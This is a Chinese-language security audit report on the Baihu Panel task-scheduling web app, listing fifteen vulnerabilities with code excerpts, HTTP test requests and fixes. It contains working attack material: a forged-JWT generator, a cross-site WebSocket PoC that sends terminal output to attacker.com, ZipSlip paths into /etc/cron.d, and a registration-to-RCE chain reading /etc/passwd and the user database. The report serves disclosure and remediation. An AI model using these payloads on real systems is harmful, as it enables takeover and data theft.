# 白虎面板 (Baihu Panel) 安全审计报告

## 审计概述

| 项目 | 内容 |
|------|------|
| **审计目标** | [baihu-panel](https://github.com/engigu/baihu-panel) |
| **技术栈** | Go (Gin Framework) + Vue 3 + SQLite/MySQL |
| **审计范围** | 全部后端入口路由、鉴权机制、文件操作、命令执行、Agent通信 |
| **审计时间** | 2026-02-27 |
| **风险等级定义** | 🔴 严重 / 🟠 高危 / 🟡 中危 / 🔵 低危 / ⚪ 信息 |

---

## 目录

1. [架构分析](#1-架构分析)
2. [漏洞发现](#2-漏洞发现)
   - [VULN-01: 开放注册导致未授权访问](#vuln-01-开放注册导致未授权访问-🔴-严重)
   - [VULN-02: Agent API 未鉴权的 Download 端点](#vuln-02-agent-api-未鉴权的-download-端点-🟠-高危)
   - [VULN-03: JWT Secret 为空时的认证绕过](#vuln-03-jwt-secret-为空时的认证绕过-🔴-严重)
   - [VULN-04: WebSocket Origin 校验缺失 (CSWSH)](#vuln-04-websocket-origin-校验缺失-cswsh-🟡-中危)
   - [VULN-05: Cookie 安全属性不足](#vuln-05-cookie-安全属性不足-🟡-中危)
   - [VULN-06: 备份恢复中的 ZipSlip 路径穿越](#vuln-06-备份恢复中的-zipslip-路径穿越-🟠-高危)
   - [VULN-07: SPA 兜底路由 HTML 注入](#vuln-07-spa-兜底路由-html-注入-🔵-低危)
   - [VULN-08: Agent WebSocket 连接的 Token 截断日志泄露](#vuln-08-agent-websocket-连接的-token-截断日志泄露-🟡-中危)
   - [VULN-09: 文件上传临时文件名可预测](#vuln-09-文件上传临时文件名可预测-🟡-中危)
   - [VULN-10: Content-Disposition 头注入](#vuln-10-content-disposition-头注入-🔵-低危)
   - [VULN-11: 暴力破解保护基于 ClientIP 可被绕过](#vuln-11-暴力破解保护基于-clientip-可被绕过-🟡-中危)
   - [VULN-12: SHA256 密码哈希无迭代强度不足](#vuln-12-sha256-密码哈希无迭代强度不足-🟡-中危)
   - [VULN-13: 归档解压无大小限制 (Decompression Bomb)](#vuln-13-归档解压无大小限制-decompression-bomb-🟡-中危)
   - [VULN-14: SSRF 风险 - reposync 代理功能](#vuln-14-ssrf-风险---reposync-代理功能-🟡-中危)
   - [VULN-15: 漏洞链 - 注册 + 命令执行实现 RCE](#vuln-15-漏洞链---注册--命令执行实现-rce-🔴-严重)
3. [已有安全措施](#3-已有安全措施)
4. [修复建议汇总](#4-修复建议汇总)

---

## 1. 架构分析

### 1.1 技术架构

```
┌─────────────┐      ┌──────────────────────────────────────┐      ┌─────────────┐
│   Browser   │─────▶│           Gin HTTP Server            │      │  Remote      │
│   (Vue SPA) │◀─────│                                      │      │  Agent       │
└─────────────┘      │  ┌────────────┐  ┌────────────────┐  │      │             │
                     │  │ Middleware │  │  Controllers   │  │      └──────┬──────┘
                     │  │  - Auth    │  │  - Auth        │  │             │
                     │  │  - Logger  │  │  - File        │  │◀────────────┘
                     │  │  - Recovery│  │  - Executor    │  │   Agent API
                     │  └────────────┘  │  - Terminal    │  │   (WebSocket/HTTP)
                     │                  │  - Settings    │  │
                     │                  │  - Agent       │  │
                     │                  │  - Dependency  │  │
                     │                  │  - Mise        │  │
                     │                  └────────┬───────┘  │
                     │                           │          │
                     │                  ┌────────▼───────┐  │
                     │                  │   Services     │  │
                     │                  │  - User        │  │
                     │                  │  - Task/Exec   │  │
                     │                  │  - Backup      │  │
                     │                  │  - Env         │  │
                     │                  └────────┬───────┘  │
                     │                           │          │
                     │                  ┌────────▼───────┐  │
                     │                  │   Database     │  │
                     │                  │  SQLite/MySQL  │  │
                     │                  └────────────────┘  │
                     └──────────────────────────────────────┘
```

### 1.2 鉴权体系

| 组件 | 实现方式 |
|------|---------|
| **用户认证** | JWT (HS256) 存储在 HttpOnly Cookie (`BHToken`) 中 |
| **密码哈希** | `SHA256(password + constant.Secret)` |
| **JWT Secret** | 从配置文件 `configs/config.ini` 的 `[security].secret` 加载 |
| **暴力破解防护** | 基于 ClientIP 的频率限制 (5次/分钟) |
| **Agent 认证** | Bearer Token (随机生成的 64 位十六进制字符串) |
| **Cookie 有效期** | 可配置，默认 7 天 |

### 1.3 路由分组

| 路由组 | 鉴权方式 | 说明 |
|--------|---------|------|
| `/api/v1/auth/login,logout,register` | 无 | 公开认证接口 |
| `/api/v1/settings/public` | 无 | 公开站点设置 |
| `/api/v1/ping` | 无 | 健康检查 |
| `/api/v1/*` (authorized) | JWT Cookie | 管理后台所有功能 |
| `/api/agent/*` | Bearer Token / 无 | Agent 通信接口 |

---

## 2. 漏洞发现

---

### VULN-01: 开放注册导致未授权访问 🔴 严重

**文件**: `internal/router/router.go:96`, `internal/controllers/auth_controller.go:126-140`

**描述**: 注册接口 `POST /api/v1/auth/register` 无任何鉴权、邀请码或管理员审批机制，任何人可直接注册新用户获取系统完全访问权限。

**风险**: 攻击者可注册账号后直接使用系统全部后台功能，包括命令执行、文件操作、终端访问等，实现完全接管。

**影响分析**:
- 注册后获得的 JWT Token 可访问所有 `authorized` 路由组
- 后台无 RBAC 权限区分（虽定义了 `AdminRole` 和 `DefaultRole`，但中间件未检查角色）

**HTTP 测试报文**:

```http
POST /api/v1/auth/register HTTP/1.1
Host: target:8052
Content-Type: application/json

{
  "username": "attacker",
  "email": "attacker@evil.com",
  "password": "password123"
}
```

**修复建议**:
1. 移除公开注册接口，或将其置于 `authorized` 路由组内仅管理员可调用
2. 增加邀请码/令牌注册机制
3. 实现 RBAC，在中间件中校验用户角色

---

### VULN-02: Agent API 未鉴权的 Download 端点 🟠 高危

**文件**: `internal/router/router.go:256`, `internal/controllers/agent_controller.go:298-312`

**描述**: `/api/agent/download` 端点在 Agent API 路由组下注册，该组无任何鉴权中间件。任何人可通过指定 `os` 和 `arch` 参数下载 Agent 二进制程序。

**风险**: 攻击者可获取 Agent 二进制文件进行逆向分析，了解 Agent 通信协议和认证机制，辅助后续攻击。

**HTTP 测试报文**:

```http
GET /api/agent/download?os=linux&arch=amd64 HTTP/1.1
Host: target:8052
```

**修复建议**: 对 Agent Download 端点增加 Token 认证检查。

---

### VULN-03: JWT Secret 为空时的认证绕过 🔴 严重

**文件**: `internal/services/config_service.go:77`, `internal/constant/constant.go:94`

**描述**: 当配置文件 `configs/config.ini` 不存在且未设置 `BH_SECRET` 环境变量时，`constant.Secret` 为空字符串 `""`。此时：
1. JWT Token 使用空密钥签名，攻击者可自行伪造任意用户的合法 Token
2. 密码哈希变为 `SHA256(password + "")`，salt 失效

**影响分析**:
- 攻击者可使用空密钥签名 JWT Token 伪造管理员身份
- 即使修改密码，攻击者只需知道 SHA256 即可自行计算密码哈希

**HTTP 测试报文** (使用空 secret 生成的伪造 Token):

```http
GET /api/v1/auth/me HTTP/1.1
Host: target:8052
Cookie: BHToken=<forged-jwt-with-empty-secret>
```

**伪造 Token 生成示例** (Go):
```go
package main

import (
    "fmt"
    "time"
    "github.com/golang-jwt/jwt/v5"
)

func main() {
    claims := jwt.MapClaims{
        "user_id":  1,
        "username": "admin",
        "exp":      time.Now().Add(24 * time.Hour).Unix(),
        "iat":      time.Now().Unix(),
    }
    token := jwt.NewWithClaims(jwt.SigningMethodHS256, claims)
    signed, _ := token.SignedString([]byte(""))  // 空密钥
    fmt.Println(signed)
}
```

**修复建议**:
1. 启动时强制检查 Secret 不为空，否则拒绝启动或自动生成随机 Secret 并持久化
2. 增加 Secret 最小长度校验 (建议 >= 32 字符)

---

### VULN-04: WebSocket Origin 校验缺失 (CSWSH) 🟡 中危

**文件**: `internal/controllers/terminal_controller.go:36-38`, `internal/controllers/agent_controller.go:22-24`

**描述**: 两处 WebSocket Upgrader 的 `CheckOrigin` 函数始终返回 `true`，不校验请求来源。

```go
var upgrader = websocket.Upgrader{
    CheckOrigin: func(r *http.Request) bool {
        return true  // 不检查 Origin
    },
}
```

**风险**: 攻击者可构造恶意网页，通过跨站 WebSocket 劫持 (Cross-Site WebSocket Hijacking) 利用受害者的已认证 Cookie 建立 WebSocket 连接，获得终端访问权限。

**攻击场景**:
1. 受害者已登录白虎面板
2. 受害者访问攻击者的恶意页面
3. 恶意页面通过 JavaScript 建立到 `ws://target:8052/api/v1/terminal/ws` 的 WebSocket 连接
4. 浏览器自动附带 `BHToken` Cookie
5. 攻击者获得受害者的终端访问权限

**PoC (恶意页面)**:

```html
<!DOCTYPE html>
<html>
<body>
<script>
  var ws = new WebSocket("ws://TARGET_HOST:8052/api/v1/terminal/ws");
  ws.onopen = function() {
    // 连接成功,已获得终端访问权限
    ws.send("id\n");
  };
  ws.onmessage = function(evt) {
    // 将终端输出发送到攻击者服务器
    fetch("https://attacker.com/exfil?data=" + btoa(evt.data));
  };
</script>
</body>
</html>
```

**修复建议**: 实现 Origin 白名单校验：

```go
CheckOrigin: func(r *http.Request) bool {
    origin := r.Header.Get("Origin")
    // 校验 Origin 是否为受信任的域名
    return origin == "" || origin == "https://your-domain.com"
}
```

---

### VULN-05: Cookie 安全属性不足 🟡 中危

**文件**: `internal/middleware/auth.go:37-38`

**描述**: 认证 Cookie 的设置缺少关键安全属性：

```go
c.SetCookie(constant.CookieName, token, maxAge, "/", "", false, true)
//                                                      ^^^^^  ^^^^
//                                                      Secure HttpOnly
```

- `Secure` 设为 `false`：Cookie 在 HTTP 明文请求中也会被发送
- `SameSite` 未设置：默认行为因浏览器而异，可能存在 CSRF 风险

**修复建议**:

```go
c.SetSameSite(http.SameSiteStrictMode)
c.SetCookie(constant.CookieName, token, maxAge, "/", "", true, true)
```

---

### VULN-06: 备份恢复中的 ZipSlip 路径穿越 🟠 高危

**文件**: `internal/services/backup_service.go:311-334`

**描述**: `restoreScriptsDir` 函数在从备份 ZIP 文件恢复 `scripts/` 目录时，未对提取的文件路径进行安全校验：

```go
func (s *BackupService) restoreScriptsDir(r *zip.ReadCloser) {
    scriptsDir := constant.ScriptsWorkDir
    for _, f := range r.File {
        if len(f.Name) > 8 && f.Name[:8] == "scripts/" {
            relPath := f.Name[8:]        // 可能包含 "../../etc/cron.d/malicious"
            fpath := filepath.Join(scriptsDir, relPath)  // 路径穿越!
            // ... 直接创建文件
        }
    }
}
```

**风险**: 攻击者可构造恶意备份文件，在 ZIP 中包含如 `scripts/../../etc/cron.d/backdoor` 的路径，在恢复时将文件写入系统任意位置。

**攻击条件**: 需要已认证用户访问 `POST /api/v1/settings/restore` 端点。可与 VULN-01（开放注册）组合。

**HTTP 测试报文**:

```http
POST /api/v1/settings/restore HTTP/1.1
Host: target:8052
Cookie: BHToken=<valid-token>
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file"; filename="evil-backup.zip"
Content-Type: application/zip

<ZIP file containing: scripts/../../etc/cron.d/backdoor>
------Boundary--
```

**修复建议**: 在 `restoreScriptsDir` 中添加路径安全校验：

```go
relPath := f.Name[8:]
fpath := filepath.Join(scriptsDir, filepath.Clean(relPath))
rel, err := filepath.Rel(scriptsDir, fpath)
if err != nil || strings.HasPrefix(rel, "..") {
    continue  // 跳过不安全的路径
}
```

---

### VULN-07: SPA 兜底路由 HTML 注入 🔵 低危

**文件**: `internal/router/router.go:278`

**描述**: SPA 兜底路由将 `urlPrefix` 配置值直接拼接到 HTML 中，未进行转义：

```go
configScript := `<script>window.__BASE_URL__ = "` + urlPrefix + `"; window.__API_VERSION__ = "/api/v1";</script>`
html = strings.Replace(html, "</head>", configScript+"</head>", 1)
```

**风险**: 如果 `urlPrefix` 配置值包含恶意 JavaScript 代码（如通过配置文件注入 `";alert(1)//`），可导致存储型 XSS。

**实际威胁等级**: 低，因为需要修改服务器配置文件或环境变量，通常需要服务器访问权限。

**修复建议**: 对 `urlPrefix` 进行 JavaScript 字符串转义或使用 JSON 编码。

---

### VULN-08: Agent WebSocket 连接的 Token 截断日志泄露 🟡 中危

**文件**: `internal/controllers/agent_controller.go:374`

**描述**: Agent WebSocket 连接时会将 Token 和 MachineID 的前几位记录到日志中：

```go
logger.Infof("[AgentWS] Token: %s..., MachineID: %s...", token[:8], machineID[:16])
```

**风险**:
1. 如果 `machineID` 长度小于 16，会导致 panic（数组越界）
2. Token 的前 8 位被记录到日志文件中，可能泄露足够信息用于暴力破解

**HTTP 测试报文** (触发 panic):

```http
GET /api/agent/ws?token=validtoken123456&machine_id=short HTTP/1.1
Host: target:8052
Connection: Upgrade
Upgrade: websocket
```

**修复建议**:
1. 在截取子串前检查长度
2. 日志中不要记录任何 Token 信息

---

### VULN-09: 文件上传临时文件名可预测 🟡 中危

**文件**: `internal/controllers/file_controller.go:390`

**描述**: 归档文件上传时，临时文件使用用户提供的原始文件名保存到系统临时目录：

```go
tempFile := filepath.Join(os.TempDir(), file.Filename)
```

**风险**:
1. 用户可控的文件名可能包含路径分隔符（如 `../../etc/malicious`），导致临时文件写入到非预期位置
2. 多用户并发时可能产生文件覆盖竞争条件

**HTTP 测试报文**:

```http
POST /api/v1/files/upload HTTP/1.1
Host: target:8052
Cookie: BHToken=<valid-token>
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="path"

.
------Boundary
Content-Disposition: form-data; name="file"; filename="../../tmp/evil.zip"
Content-Type: application/zip

<zip file content>
------Boundary--
```

**修复建议**: 使用 `os.CreateTemp` 生成唯一临时文件名：

```go
tmpFile, err := os.CreateTemp("", "baihu-upload-*.tmp")
```

---

### VULN-10: Content-Disposition 头注入 🔵 低危

**文件**: `internal/controllers/file_controller.go:489`, `internal/controllers/settings_controller.go:308`

**描述**: 文件下载时，文件名直接拼接到 `Content-Disposition` 头中，未进行编码：

```go
c.Header("Content-Disposition", "attachment; filename="+filepath.Base(fullPath))
```

**风险**: 如果文件名包含特殊字符（换行符、引号等），可能导致 HTTP 响应头注入。

**修复建议**: 使用 RFC 5987 规范编码文件名：

```go
c.Header("Content-Disposition", fmt.Sprintf(`attachment; filename*=UTF-8''%s`, url.PathEscape(filename)))
```

---

### VULN-11: 暴力破解保护基于 ClientIP 可被绕过 🟡 中危

**文件**: `internal/controllers/auth_controller.go:52-64`

**描述**: 暴力破解防护基于 `c.ClientIP()` 进行限流。在反向代理场景下，Gin 的 `ClientIP()` 会读取 `X-Forwarded-For` 或 `X-Real-IP` 请求头。

**风险**: 攻击者可通过伪造 `X-Forwarded-For` 头来绕过基于 IP 的暴力破解限制。

**HTTP 测试报文**:

```http
POST /api/v1/auth/login HTTP/1.1
Host: target:8052
Content-Type: application/json
X-Forwarded-For: 1.2.3.4

{"username":"admin","password":"attempt1"}
```

```http
POST /api/v1/auth/login HTTP/1.1
Host: target:8052
Content-Type: application/json
X-Forwarded-For: 5.6.7.8

{"username":"admin","password":"attempt2"}
```

**修复建议**:
1. 使用 `gin.SetTrustedProxies()` 配置受信任的代理 IP
2. 同时基于用户名进行限流
3. 使用帐户锁定机制

---

### VULN-12: SHA256 密码哈希无迭代强度不足 🟡 中危

**文件**: `internal/services/user_service.go:18-21`

**描述**: 密码使用单次 SHA256 加盐哈希：

```go
func (us *UserService) hashPassword(password string) string {
    hash := sha256.Sum256([]byte(password + constant.Secret))
    return hex.EncodeToString(hash[:])
}
```

**风险**: SHA256 单次哈希可被 GPU 快速暴力破解。现代 GPU 可以达到每秒数十亿次 SHA256 计算。

**修复建议**: 使用专用密码哈希函数：

```go
import "golang.org/x/crypto/bcrypt"

func hashPassword(password string) (string, error) {
    hash, err := bcrypt.GenerateFromPassword([]byte(password), bcrypt.DefaultCost)
    return string(hash), err
}
```

---

### VULN-13: 归档解压无大小限制 (Decompression Bomb) 🟡 中危

**文件**: `internal/utils/archive.go:49`, `internal/utils/archive.go:117`

**描述**: 归档文件解压时使用无限制的 `io.Copy`，未检查压缩比和解压后大小：

```go
_, err = io.Copy(outFile, rc)       // ZIP 解压
_, err := io.Copy(outFile, tr)      // TAR 解压
```

**风险**: 攻击者可上传特制的压缩炸弹（如 42.zip），一个几 KB 的压缩文件解压后可产生 TB 级数据，导致磁盘空间耗尽和服务拒绝。

**HTTP 测试报文**:

```http
POST /api/v1/files/upload HTTP/1.1
Host: target:8052
Cookie: BHToken=<valid-token>
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="path"

.
------Boundary
Content-Disposition: form-data; name="file"; filename="bomb.zip"
Content-Type: application/zip

<decompression bomb zip file>
------Boundary--
```

**修复建议**: 使用 `io.LimitedReader` 限制解压大小：

```go
limited := &io.LimitedReader{R: rc, N: maxDecompressedSize}
_, err = io.Copy(outFile, limited)
```

---

### VULN-14: SSRF 风险 - reposync 代理功能 🟡 中危

**文件**: `cmd/reposync/reposync.go:219-266`

**描述**: `reposync` 的 `syncURL` 功能可以下载任意 URL 的内容到本地文件系统。当通过任务调度执行时，可通过配置仓库同步任务指定任意 URL（包括内网地址）。

**风险**: 通过创建仓库同步任务，攻击者可以：
1. 扫描内网服务 (SSRF)
2. 读取内网 HTTP 服务的响应内容
3. 访问云平台元数据接口 (如 `http://169.254.169.254/`)

**攻击路径**: 
1. 注册账号 (VULN-01) 或使用已有账号
2. 创建类型为 `repo` 的任务，`source_type` 设为 `url`
3. `source_url` 指向内网地址
4. 执行任务获取内网资源

**修复建议**:
1. 对 URL 进行白名单校验，禁止访问私有 IP 范围
2. 增加 URL scheme 限制（仅允许 http/https）
3. 禁止访问云平台元数据地址

---

### VULN-15: 漏洞链 - 注册 + 命令执行实现 RCE 🔴 严重

**攻击链路**:

```
VULN-01 (开放注册) → 获取认证 Token → 命令执行/终端访问 → 服务器完全控制
```

**步骤**:

**Step 1: 注册新用户**

```http
POST /api/v1/auth/register HTTP/1.1
Host: target:8052
Content-Type: application/json

{
  "username": "attacker",
  "email": "attacker@evil.com",
  "password": "P@ssw0rd123"
}
```

**Step 2: 登录获取 Token**

```http
POST /api/v1/auth/login HTTP/1.1
Host: target:8052
Content-Type: application/json

{
  "username": "attacker",
  "password": "P@ssw0rd123"
}
```

响应中 `Set-Cookie: BHToken=<jwt-token>` 即为认证凭据。

**Step 3: 执行任意命令**

```http
POST /api/v1/execute/command HTTP/1.1
Host: target:8052
Cookie: BHToken=<jwt-token-from-step-2>
Content-Type: application/json

{
  "command": "id && cat /etc/passwd && whoami"
}
```

**Step 4: 或通过终端获得交互式 Shell**

```http
GET /api/v1/terminal/ws HTTP/1.1
Host: target:8052
Cookie: BHToken=<jwt-token-from-step-2>
Connection: Upgrade
Upgrade: websocket
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
```

**Step 5: 也可通过文件操作写入 WebShell 或读取敏感文件**

```http
GET /api/v1/files/content?path=../../etc/passwd HTTP/1.1
Host: target:8052
Cookie: BHToken=<jwt-token-from-step-2>
```

注意：文件操作有 `checkPath` 保护，但命令执行和终端访问无此限制，攻击者可直接通过命令读取任意文件。

**Step 6: 也可通过读取配置数据库获取管理员密码哈希**

```http
POST /api/v1/execute/command HTTP/1.1
Host: target:8052
Cookie: BHToken=<jwt-token-from-step-2>
Content-Type: application/json

{
  "command": "cat data/baihu.db | strings | grep -i admin"
}
```

**影响**: 完全远程代码执行 (RCE)，无需任何已有凭据。

---

## 3. 已有安全措施

| 措施 | 评估 |
|------|------|
| **文件操作路径检查 (`checkPath`)** | ✅ 有效。使用 `filepath.Rel` 检查相对路径是否以 `..` 开头，防止目录穿越 |
| **归档解压 ZipSlip 防护** | ✅ 有效。`archive.go` 中的 `ExtractZip` 和 `extractTarReader` 均有路径穿越检查 |
| **JWT HttpOnly Cookie** | ✅ 有效。Cookie 设置了 `HttpOnly=true`，防止 XSS 窃取 Token |
| **暴力破解限速** | ⚠️ 部分有效。基于 IP 限制，可被 `X-Forwarded-For` 绕过 |
| **演示模式保护** | ✅ 有效。`DemoMode` 下禁用了终端和密码修改 |
| **Agent Token 认证** | ✅ 有效。Heartbeat、GetTasks、ReportResult 均校验 Bearer Token |
| **Agent WebSocket 限流** | ✅ 有效。有 IP 级别的连接频率限制 |

---

## 4. 修复建议汇总

### 🔴 严重 - 需立即修复

| 编号 | 漏洞 | 修复方案 |
|------|------|---------|
| VULN-01 | 开放注册 | 将注册端点移到 authorized 路由组或添加管理员审批 |
| VULN-03 | 空 Secret | 启动时校验 Secret 非空且长度 >= 32，否则拒绝启动 |
| VULN-15 | RCE 漏洞链 | 修复 VULN-01 即可阻断链路 |

### 🟠 高危 - 尽快修复

| 编号 | 漏洞 | 修复方案 |
|------|------|---------|
| VULN-02 | Agent 下载未鉴权 | 增加 Token 校验 |
| VULN-06 | 备份恢复 ZipSlip | 添加路径安全检查 |

### 🟡 中危 - 计划修复

| 编号 | 漏洞 | 修复方案 |
|------|------|---------|
| VULN-04 | CSWSH | 实现 Origin 白名单校验 |
| VULN-05 | Cookie 安全属性 | 设置 `Secure=true` 和 `SameSite=Strict` |
| VULN-08 | 日志 Token 泄露 | 移除日志中的 Token 信息，修复 panic |
| VULN-09 | 临时文件名可控 | 使用 `os.CreateTemp` |
| VULN-11 | IP 限流绕过 | 配置受信任代理，增加基于用户名的限流 |
| VULN-12 | 弱密码哈希 | 使用 bcrypt 替换 SHA256 |
| VULN-13 | 解压炸弹 | 限制解压文件大小和数量 |
| VULN-14 | SSRF | URL 白名单和内网地址过滤 |

### 🔵 低危 - 建议修复

| 编号 | 漏洞 | 修复方案 |
|------|------|---------|
| VULN-07 | HTML 注入 | JSON 编码 urlPrefix |
| VULN-10 | Header 注入 | RFC 5987 编码文件名 |

---

## 免责声明

本报告仅用于安全研究和漏洞修复目的。报告中的测试报文模板仅供安全测试使用，不得用于未授权的渗透测试或攻击行为。使用者需遵守相关法律法规，对使用本报告信息所产生的后果自行负责。
